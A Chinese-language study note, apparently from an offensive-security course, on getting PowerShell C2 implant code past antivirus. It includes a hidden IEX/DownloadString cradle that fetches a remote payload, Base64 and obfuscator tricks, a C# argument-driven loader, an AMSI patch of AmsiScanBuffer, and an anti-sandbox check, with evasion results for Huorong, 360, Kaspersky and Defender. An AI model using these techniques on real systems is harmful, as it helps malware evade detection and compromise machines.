---
tags: [安全, 免杀, 待核对]
---

# PowerShell 无文件落地与 C Sharp 参数调用

把 C2 上线代码交给 PowerShell 有两种落地形态：落一个 `.ps1`，或只给一条命令让它在内存里跑完；两者都会被脚本层查杀盯住，于是把代码从脚本里挪走，或塞进 C# 编译的 exe 当参数传入。

## `.ps1` 落地必须带执行策略参数才跑得起来

Win7 之后系统原生认识 `.ps1`，不用装运行库，但双击或直接敲文件名都不行：执行策略默认把脚本当数据，得用 `powershell -ExecutionPolicy Bypass -File <脚本.ps1>` 放行，`Bypass` 与 `Unrestricted` 都行，cmd 里调用同样要带。绕法还有把内容用管道喂给另一个进程（`Get-Content <脚本.ps1> | powershell -NoProfile -`）。落地版要分 32/64 位两份，代码结构与免杀思路都不同；不落地的命令不分位数。

## 无文件落地是同一段上线代码换了投递方式

Command 生成的是一条长命令，尾部是编码过的上线代码；Web 投递把它放到服务端路径，命令里只留下载地址。原形结构为 `powershell -nop -w hidden -c "<执行语句>"`，常见写法是 `IEX` 接 `(New-Object Net.WebClient).DownloadString('<靶机>/x')`。`IEX`、`DownloadString`、`-nop`、`-w hidden` 本身就是最稳定的静态特征。

## 脚本层三招：Base64 混淆、远程分离、改模板特征

- **[Base64](https://developer.mozilla.org/zh-CN/docs/Glossary/Base64) 混淆**：上线代码编码后存进变量，脚本里解码再执行；明码特征挪进编码串，解码函数仍在。
- **远程分离**：编码串另存为 `.txt` 放本机 Web 目录（演示用 85 端口），脚本改用 `DownloadString` 从 `<靶机>` 拉取、解码、执行，特征不再落在脚本里。
- **改模板特征**：全局替换 `$` 开头的变量名与函数名，把 Base64 解码段换成字节流写法；2022 年能免，现在火绒、360、卡巴、Defender 全杀。

前两步叠加时静态过了火绒和 360，执行却被 Defender 拦、卡巴删文件：判据要落到能不能上线。

## 混淆器路线：先消代码特征，再叠工具特征

`Invoke-Obfuscation` 走菜单：`Import-Module .\Invoke-Obfuscation.psd1` 载入，`set scriptpath` 指定脚本，`token` 做 token 级部分混淆（`all` 是全部），`encoding` 选 5 走 ascii 编码，`out` 生成文件。一次混淆只过火绒；输出再走第二遍，四家静态全过、执行仍被拦。于是换冷门项目如 `AES-Encoder`：`Invoke-AES-Encoder -InFile <输入> -OutFile <输出> -Iterations 3`，挑刚更新、未进特征库的，而不是名气大的老工具。换冷门等价于自写，用的人一多又有特征；先改代码特征再混淆，是为了不让两重特征叠加。

## 命令层混淆大多只够过火绒

原形命令四家全部动态拦截。大小写拆分加 `+` 拼接（`'ht'+'tP://<靶机>/...'`）已全挂；`cmd /c` 调 PowerShell 时用反引号打断 `Net.WebClient` 这类关键字、cmd 层再用 `^` 打断 `IEX`，再用管道 `| powershell -` 执行，这条只过了火绒，360 需先清旧阻止项；环境变量拼串仍被拦。卡巴会标记，360 与 Defender 都拦，照抄现成写法没有出路。

## C# 包一层：exe 只做解码，上线代码走参数

换成 C# 写的 exe 执行 PowerShell 代码，理由是基于 .NET、与 PowerShell 同源。逻辑是取第一个命令行参数 → Base64 解码 → 用 `runspace` 的脚本执行函数跑起来；exe 自身不含上线代码，代码从外部传入，文件层面没有可匹配的脚本特征。编译用 `C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe`，加 `/reference` 引 `System.Management.Automation.dll`、`/out` 指定产物名，用法是 `ps.exe <base64 后的上线代码>`。火绒直接过，360 上线且回显正常，卡巴无反应（文件被删），Defender 报可疑后拦。首次执行抛异常是参数不全，不是编译问题。

## 补 AMSI 绕过与反沙箱才轮得到 Defender

AMSI 是 Win10 之后的接口，脚本交给引擎前先送检，PowerSploit、PowerView、CS 的 PowerShell payload 基本都被它拦下。绕法是打补丁：`LoadLibrary` 载入 `amsi.dll`、`GetProcAddress` 取 `AmsiScanBuffer`，`VirtualProtect` 把开头几字节改成可读写执行（`0x40`），写入直接返回 `0x80070057` 的短桩；字符串按 `"a"+"m"+"s"+"i"` 拼、函数名拆开，为零静态匹配。反沙箱按进程数低于阈值直接 `Environment.Exit(0)`，另有签名检查与 `1.txt` 探测（[[抗沙箱、防调试与组合加载]]）。代码只在命令行带 `-S` 时才调绕过函数，忘加等于没打。编译上 `csc` 直接编报错，得建 VS 项目、补 DLL 引用、把目标框架从 4.0 换成 4.5。补完 Defender 与 360 都能上线，卡巴仍过不了。

## 按引擎分别记账，而不是按手法记账

火绒多数方案能过；360 要混淆加 AMSI 绕过；卡巴对得上老混淆器；Defender 必须绕 AMSI。静态过、动态过、成功回连是三件事，要分开记（[[免杀对象与免杀目标]]）。公开手法约一年进特征库，改特征是前提而非结果，再往下才是 [[AMSI 与 ETW 绕过]]。

来源：第 155 天讲义；第 155 天视频笔记。相关：[[AMSI 与 ETW 绕过]]、[[抗沙箱、防调试与组合加载]]、[[免杀对象与免杀目标]]、[[冷门语言 Loader]]

[[安全|返回安全]]

![[安全概念索引#代码来源与执行控制|专题导航]]
